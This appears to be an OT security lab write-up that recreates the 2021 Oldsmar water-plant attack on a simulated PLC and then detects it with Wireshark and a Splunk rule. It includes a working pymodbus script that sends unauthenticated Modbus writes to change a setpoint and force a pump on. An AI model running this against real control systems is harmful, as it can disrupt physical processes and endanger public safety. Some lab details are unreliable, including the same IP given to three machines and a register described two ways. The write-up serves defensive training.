# OT Security Lab: Simulating and Detecting Unauthorized Modbus Writes

**Platform:** VMware Workstation | **Environment:** Windows 11, Ubuntu Server 24.04, Kali Linux  
**Protocols:** Modbus TCP (port 502) | **Tools:** OpenPLC Runtime v4, Ignition SCADA, pymodbus, Wireshark, Splunk  
**Threat Model:** Oldsmar Water Treatment Plant Attack (2021)

---

## Overview

This lab builds a functional two-layer OT (Operational Technology) environment simulating a water treatment plant control system. The setup mirrors the architecture used by real municipal water utilities: a PLC running automated pump control logic at the field level, connected via Modbus TCP to a SCADA platform at the supervisory level.

The lab demonstrates the core vulnerability of legacy OT protocols: **Modbus TCP has no authentication and no encryption**. Any device on the network can read sensor values and write control commands to a PLC without credentials. This is not a theoretical risk. In February 2021, an attacker exploited exactly this access model at the Oldsmar, Florida water treatment plant, attempting to raise sodium hydroxide concentrations to 111 times the safe level.

The lab replicates that threat model, then builds the detection capability that would have caught it.

---

## Threat Model: The Oldsmar Attack

| Detail | Value |
|--------|-------|
| Date | February 5, 2021 |
| Target | City of Oldsmar, Florida water treatment plant |
| Population served | ~15,000 residents |
| Initial access | TeamViewer remote desktop, shared credentials, no MFA |
| Action | Raised sodium hydroxide setpoint from 100 ppm to 11,100 ppm (110x increase) |
| Detection | On-shift operator visually noticed cursor moving and setpoint changing |
| Impact | None (operator intervened manually in real time) |
| Attribution | Never publicly confirmed |

**Why this matters for municipal utilities:** The attack required no custom malware, no zero-day exploit, and no sophisticated tooling. It required one thing: network access to the HMI with a valid credential. The controls that would have stopped it are the same controls this lab tests: MFA on remote access, session monitoring, and behavioral alerting on setpoint changes from unauthorized sources.

---

## Lab Architecture

### Network Layout

| VM | Role | IP | OS |
|----|------|----|----|
| Ubuntu Server | OpenPLC Runtime (PLC simulation) | 192.168.10.30 | Ubuntu 24.04 LTS |
| Windows 11 | OpenPLC Editor (EWS) + Ignition SCADA | 192.168.10.30* | Windows 11 |
| Kali Linux | Attacker simulation | 192.168.10.40 | Kali Rolling |
| Ubuntu Server | Splunk Enterprise (detection) | 192.168.10.30 | Ubuntu 24.04 LTS |

*Both machines share the VMware Host-Only network at 192.168.10.0/24.

### Purdue Model Mapping

The lab implements Levels 0 through 2 of the Purdue Enterprise Reference Architecture, the standard framework used to describe OT network layering at utilities:

```
+------------------------------------------------------------------+
|  LEVEL 2: Supervisory Control                                    |
|  Ignition SCADA (Windows 11 VM)                                  |
|  - HMI screen showing tank level, pump status, alarms            |
|  - Historian logging all process values with timestamps          |
|  - Operator view: the screen the Oldsmar attacker hijacked       |
+------------------------------------------------------------------+
                          |
                    Modbus TCP
                      Port 502
                          |
+------------------------------------------------------------------+
|  LEVEL 1: Basic Control                                          |
|  OpenPLC Runtime v4 (Ubuntu Server VM)                           |
|  - Executes IEC 61131-3 ladder logic in real-time scan cycles    |
|  - Controls: START_BTN, STOP_BTN, PUMP_MOTOR outputs            |
|  - Accepts read/write commands from any Modbus TCP client        |
+------------------------------------------------------------------+
                          |
                    Physical I/O
                   (simulated in PLC)
                          |
+------------------------------------------------------------------+
|  LEVEL 0: Physical Process (simulated)                          |
|  Water tank level sensor, pump motor coil, inlet valve          |
|  Logic: if level < 20% start pump, if level > 80% stop pump     |
+------------------------------------------------------------------+
```

### Attack and Detection Flow

```mermaid
sequenceDiagram
    participant K as Kali VM (Attacker)
    participant PLC as OpenPLC (Ubuntu)
    participant SCADA as Ignition SCADA (Windows)
    participant SPL as Splunk (Defender)

    SCADA->>PLC: Modbus TCP poll (FC3 read registers) every 5s
    PLC-->>SCADA: Tank level: 45%, Pump: OFF, Valve: OPEN

    Note over K: Unauthorized access begins
    K->>PLC: Modbus TCP FC6 write register 0 = 110
    Note over PLC: Tank level setpoint overwritten to 110%
    PLC-->>SCADA: Tank level: 110% (CRITICAL ALARM)

    Note over SCADA: HMI alarm fires, level graphic goes red

    K->>PLC: Modbus TCP FC5 write coil 0 = TRUE
    Note over PLC: PUMP_MOTOR forced ON regardless of logic

    Note over SPL: Passive monitor detects FC6 from unexpected source IP
    SPL->>SPL: Alert: "Unauthorized Modbus write from 192.168.10.40"
```

---

## What Was Built

### 1. PLC Ladder Logic (Water Pump Control)

The ladder logic program implements a basic water tank level control circuit, the same functional pattern used in real water distribution pump stations. The program runs on OpenPLC Runtime v4 on Ubuntu Server.

**Program: Water Utilities Demo**

| Variable | IEC Address | Type | Description |
|----------|-------------|------|-------------|
| START_BTN | %IX0.0 | Digital Input | Normally open start contact |
| STOP_BTN | %IX0.1 | Digital Input | Normally closed stop contact |
| PUMP_MOTOR | %QX0.0 | Digital Output | Pump motor coil (seal-in circuit) |
| TANK_LEVEL | %IW0 | Analog Input | Tank level 0-100% (Modbus HR0) |
| INLET_VALVE | %QX0.1 | Digital Output | Inlet valve control |

**Ladder logic rung (plain English):** If START_BTN is pressed AND PUMP_MOTOR is not already running AND STOP_BTN is not pressed, energize PUMP_MOTOR. The PUMP_MOTOR contact seals in the rung so the pump stays running after the button is released. STOP_BTN breaks the rung and de-energizes the motor.

```
Rung 1:
  START_BTN    PUMP_MOTOR(R)    STOP_BTN
    --| |-------(  )--------------|/|----( )
         |
    PUMP_MOTOR
    --| |--
```

**Compilation output:**
```
[09-06-26 22:37:37]: PLC started.
[09-06-26 22:37:37]: Upload complete.
[09-06-26 22:37:37]: Compilation complete
```

### 2. Modbus TCP Interface

OpenPLC Runtime v4 exposes a Modbus TCP slave (server) on port 502 after the slave device feature is enabled via the REST API. IEC 61131-3 variable addresses map to standard Modbus registers automatically:

| IEC Address | Modbus Register Type | Register Number |
|-------------|---------------------|-----------------|
| %IX0.0 (START_BTN) | Discrete Input | 10001 |
| %QX0.0 (PUMP_MOTOR) | Coil | 00001 |
| %IW0 (TANK_LEVEL) | Input Register | 30001 |
| %QW0 (setpoint) | Holding Register | 40001 |

Any Modbus TCP client that can reach 192.168.10.30:502 can read all of these values and write to coils and holding registers without authentication.

### 3. SCADA and HMI (Ignition)

Ignition by Inductive Automation connects to OpenPLC as a Modbus TCP device. Tags created in Ignition Designer map directly to the Modbus registers above. The Perspective HMI view displays:

- Live tank level gauge (bound to TANK_LEVEL holding register)
- Pump run/stop status indicator (bound to PUMP_MOTOR coil)
- Alarm display (High Level alarm at 85%, Low Level alarm at 15%)
- Setpoint input field (writable, maps to holding register 0)

The Historian module logs all tag values at 1-second resolution automatically.

---

## Attack Simulation

### Unauthorized Modbus Write (Oldsmar Replication)

The following Python script replicates the Oldsmar attack pattern: connecting to the PLC's Modbus TCP port from an unauthorized source IP and overwriting a process setpoint.

```python
#!/usr/bin/env python3
"""
Oldsmar Attack Simulation
Sends unauthorized Modbus write to OpenPLC water treatment simulation.
Replicates the February 2021 Oldsmar, Florida water plant attack pattern.

Target: OpenPLC Runtime at 192.168.10.30:502
Attack: Overwrite tank level setpoint to simulate chemical dosing manipulation
"""

from pymodbus.client import ModbusTcpClient
import time

TARGET_IP = "192.168.10.30"
TARGET_PORT = 502
UNIT_ID = 1

TANK_LEVEL_REGISTER = 0   # Holding register 0 = TANK_LEVEL
PUMP_COIL = 0             # Coil 0 = PUMP_MOTOR

def simulate_oldsmar_attack():
    client = ModbusTcpClient(TARGET_IP, port=TARGET_PORT)

    if not client.connect():
        print(f"[!] Could not connect to {TARGET_IP}:{TARGET_PORT}")
        return

    print(f"[*] Connected to OpenPLC at {TARGET_IP}:{TARGET_PORT}")
    print(f"[*] No authentication required - Modbus has no auth mechanism")

    # Read current state (what the attacker would do first for recon)
    result = client.read_holding_registers(TANK_LEVEL_REGISTER, 1, unit=UNIT_ID)
    print(f"[*] Current tank level register: {result.registers[0]}")

    # Replicate Oldsmar: raise setpoint to dangerous level
    # Real attack: 100 ppm NaOH raised to 11,100 ppm
    # Lab simulation: raise tank level register to 110 (110%, above all alarms)
    print(f"[!] Writing malicious setpoint to register {TANK_LEVEL_REGISTER}...")
    client.write_register(TANK_LEVEL_REGISTER, 110, unit=UNIT_ID)

    time.sleep(1)

    # Verify write succeeded
    result = client.read_holding_registers(TANK_LEVEL_REGISTER, 1, unit=UNIT_ID)
    print(f"[!] Register value after write: {result.registers[0]}")
    print(f"[!] SCADA alarm should now be active - check Ignition HMI")

    # Force pump on regardless of process state
    print(f"[!] Forcing PUMP_MOTOR coil ON via unauthorized write...")
    client.write_coil(PUMP_COIL, True, unit=UNIT_ID)

    print(f"[*] Attack simulation complete")
    print(f"[*] Detection artifact: FC6 write from 192.168.10.40 (not the authorized SCADA master)")

    client.close()

if __name__ == "__main__":
    simulate_oldsmar_attack()
```

**What this demonstrates:**
- Modbus TCP accepts write commands from any IP without authentication
- A single script can overwrite process setpoints and force actuator states
- The attack traffic is indistinguishable from legitimate SCADA commands at the protocol level
- Source IP is the only differentiator between authorized and unauthorized commands

---

## Detection

### What the Attack Looks Like in Wireshark

Filter: `modbus`

The unauthorized write generates a Modbus TCP packet with:
- **Function Code 6** (Write Single Register) or **FC16** (Write Multiple Registers)
- **Source IP:** 192.168.10.40 (Kali attacker)
- **Destination IP:** 192.168.10.30 port 502
- **Register address:** 0x0000
- **Value:** 0x006E (110 decimal)

The legitimate SCADA polling traffic shows only Function Code 3 (Read Holding Registers) from 192.168.10.30. Any FC6 or FC16 from any other source is unauthorized.

### Splunk Detection Rule

```splunk
index=ot_network dest_port=502
| rex field=_raw "Function Code: (?<fc>\d+)"
| where fc IN ("6", "16", "5", "15")
| where src_ip!="192.168.10.30"
| eval severity="CRITICAL"
| eval description="Unauthorized Modbus write command from " + src_ip
| eval threat_model="Oldsmar-style HMI/setpoint manipulation"
| table _time, src_ip, dest_ip, fc, description, threat_model
| sort -_time
```

**Alert logic:** Any Modbus write function code (FC5, FC6, FC15, FC16) originating from any IP other than the authorized SCADA master (192.168.10.30) triggers a critical alert. This detection rule would have fired at Oldsmar within seconds of the attacker's first write command.

### Detection Coverage vs. MITRE ATT&CK for ICS

| ATT&CK for ICS Tactic | Technique | Detected? |
|----------------------|-----------|-----------|
| Initial Access | Remote Services | Partially (network logs) |
| Lateral Movement | Default Credentials | No (requires auth logging) |
| Impair Process Control | Unauthorized Command Message | Yes (Modbus write alert) |
| Inhibit Response Function | Modify Parameter | Yes (setpoint change alert) |
| Impact | Loss of Control | Yes (alarm on SCADA) |

---

## Key Security Findings

**1. Modbus TCP provides zero access control.** The connection from Kali to OpenPLC required no credentials, no certificate, and no session establishment beyond a standard TCP handshake. The protocol was designed in 1979 for physically isolated networks. That assumption no longer holds.

**2. The attack and legitimate SCADA traffic are protocol-identical.** A Modbus FC6 write from the attacker's IP is byte-for-byte identical to an FC6 write from the authorized SCADA master, except for the source IP address. Source IP is the only differentiator, which means network segmentation is the primary defense, not protocol-level security.

**3. Passive detection works without disrupting operations.** The Splunk detection rule operates entirely on network traffic observed passively. It does not touch the PLC, does not introduce latency into control loops, and does not require any agent on the OT device. This is the correct detection model for environments where active security tooling risks crashing legacy equipment.

**4. The detection gap at Oldsmar was alerting, not architecture.** The attacker's write commands would have been visible in network traffic. The plant had no passive monitoring feeding into an alerting platform. The operator caught it visually. This lab demonstrates the automated detection layer that should sit between the passive monitor and the on-call analyst.

---

## Lab Components and Versions

| Component | Version | Purpose |
|-----------|---------|---------|
| OpenPLC Runtime | v4 (Autonomy Logic fork) | PLC simulation, Modbus TCP slave |
| OpenPLC Editor | v4 | Ladder logic authoring, program upload |
| Inductive Automation Ignition | 8.x | SCADA platform, HMI, Historian |
| pymodbus | 3.x | Modbus TCP client for attack simulation |
| Splunk Enterprise | 9.x | SIEM, detection, alerting |
| Wireshark | 4.x | Protocol analysis, packet capture |
| VMware Workstation | 17.x | Lab hypervisor |

---

## Skills Demonstrated

- OT network architecture (Purdue model, Levels 0-2)
- IEC 61131-3 ladder logic programming and PLC runtime operation
- Modbus TCP protocol mechanics and security limitations
- SCADA/HMI platform configuration (Ignition)
- OT-specific threat modeling (Oldsmar attack chain)
- Passive monitoring principles and sensor placement
- Detection engineering against industrial protocol anomalies
- MITRE ATT&CK for ICS mapping
- Security analysis without disrupting operational processes

---

## References

- CISA ICS Advisory: Water and Wastewater Sector Cyber Intrusions (2021)
- NIST SP 800-82 Rev 3: Guide to Operational Technology Security
- MITRE ATT&CK for ICS: https://attack.mitre.org/matrices/ics/
- OpenPLC Project: https://openplcproject.com
- Inductive Automation Ignition: https://inductiveautomation.com
- Modbus Application Protocol Specification v1.1b3
